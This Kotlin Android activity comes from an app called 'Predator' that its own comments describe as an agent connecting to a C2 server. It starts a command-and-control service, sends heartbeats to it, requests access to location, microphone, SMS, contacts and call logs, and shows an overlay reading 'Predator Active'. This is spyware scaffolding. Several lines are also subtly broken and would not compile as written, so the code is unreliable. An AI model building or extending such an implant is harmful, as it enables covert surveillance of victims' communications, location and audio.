package com.predator.agent

import android.Manifest
import android.app.Activity
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.ServiceConnection
import android.content.pm.PackageManager
import android.graphics.PixelFormat
import android.os.Build
import android.os.Bundle
import android.os.IBinder
import android.view.Gravity
import android.view.LayoutInflater
import android.view.View
import android.view.WindowManager
import android.widget.FrameLayout
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.appcompat.widget.Toolbar
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import com.predator.agent.data.DeviceInfo
import kotlinx.coroutines.launch

/**
 * Predator Main Activity - Hello World Agent
 * Initial activity that handles permissions and connects to C2 server
 */
class MainActivity : AppCompatActivity() {

    private lateinit var windowManager: WindowManager
    private lateinit var toolbar: Toolbar
    private lateinit var statusText: TextView
    private lateinit var c2Service: C2Service
    private lateinit var deviceInfo: DeviceInfo
    private var serviceConnected = false
    private var deviceInfoChangedListener: ((DeviceInfo) -> Unit)? = null

    companion object {
        private const val REQUEST_PERMISSIONS = 1001
        private const val STATUS_CONNECTED = "● Connected"
        private const val STATUS_DISCONNECTED = "○ Disconnected"
        private const val STATUS_CONNECTING = "○ Connecting..."
        private const val STATUS_BUSY = "● Busy"
    }

    private val serviceConnection = object : ServiceConnection {
        override fun onServiceConnected(name: ComponentName?, service: IBinder?) {
            val binder = service as C2Service.LocalBinder
            c2Service = binder.service
            serviceConnected = true
            updateStatus(STATUS_CONNECTED)
            onServiceConnected()
        }

        override fun onServiceDisconnected(name: ComponentName?) {
            c2Service = C2Service(this@MainActivity)
            serviceConnected = false
            updateStatus(STATUS_DISCONNECTED)
            onServiceDisconnected()
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        windowManager = getSystemService(Context.WINDOW_SERVICE) as WindowManager
        toolbar = findViewById(R.id.toolbar)
        statusText = findViewById(R.id.statusText)

        deviceInfo = DeviceInfo(this)

        // Initialize C2 service
        Intent(this, C2Service::class.java).also {
            startForegroundService(it)
            bindService(it, serviceConnection, Context.BIND_AUTO_CREATE)
        }

        // Request permissions
        requestPermissions()

        // Create floating window
        createFloatingWindow()

        // Send heartbeat
        sendHeartbeat()
    }

    override fun onStart() {
        super.onStart()
        Intent(this, C2Service::class.java).also {
            startForegroundService(it)
        }
    }

    override fun onResume() {
        super.onResume()
        // Refresh UI when activity resumes
        refreshUI()
    }

    override fun onPause() {
        super.onPause()
    }

    override fun onStop() {
        super.onStop()
    }

    override fun onDestroy() {
        super.onDestroy()
        // Unbind service
        if (serviceConnected) {
            unbindService(serviceConnection)
            serviceConnected = false
        }
        // Destroy C2 service
        c2Service.stopForeground()
    }

    private fun requestPermissions() {
        val permissions = mutableListOf(
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_CALL_LOG
        )

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            permissions.add(Manifest.permission.POST_NOTIFICATIONS)
        }

        if (ContextCompat.checkSelfPermission(this, Manifest.permission.FOREGROUND_SERVICE).isPermissionGranted) {
            permissions.add(Manifest.permission.FOREGROUND_SERVICE)
            permissions.add(Manifest.permission.FOREGROUND_SERVICE_MICROPHONE)
            permissions.add(Manifest.permission.FOREGROUND_SERVICE_DATA_SYNC)
        }

        ActivityCompat.requestPermissions(this, permissions.toTypedArray(), REQUEST_PERMISSIONS)
    }

    private fun onServiceConnected() {
        deviceInfoChangedListener?.invoke(deviceInfo)
        sendHeartbeat()
        updateStatus(STATUS_CONNECTED)
    }

    private fun onServiceDisconnected() {
        updateStatus(STATUS_DISCONNECTED)
    }

    private fun createFloatingWindow() {
        val windowParams = WindowManager.LayoutParams().apply {
            type = WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
            format = PixelFormat.TRANSLUCENT
            flags = WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or
                    WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL
            gravity = Gravity.TOP or Gravity.START
            x = 10
            y = 10
            width = 300
            height = 60
            softInputMode = WindowManager.LayoutParams.SOFT_INPUT_ADJUST_RESIZE
        }

        val view = createFloatingView()
        windowManager.addView(view, windowParams)
    }

    private fun createFloatingView(): FrameLayout {
        val layout = FrameLayout(this).apply {
            background = android.graphics.Color.argb(0x80, 0, 0, 0)
        }

        val textView = TextView(this).apply {
            id = android.R.id.text1
            text = "Predator Active"
            gravity = android.view.Gravity.CENTER
            padding = 10
            textSize = 12f
            setTextColor(ContextCompat.getColor(this@MainActivity, R.color.predator_green))
            setFontStyle(android.graphics.Typeface.BOLD)
        }

        layout.addView(textView)
        return layout
    }

    private fun refreshUI() {
        // Refresh UI components
        updateStatus(statusText.text.toString())
    }

    private fun updateStatus(status: String) {
        statusText.text = status
    }

    private fun sendHeartbeat() {
        c2Service.sendHeartbeat()
    }
}
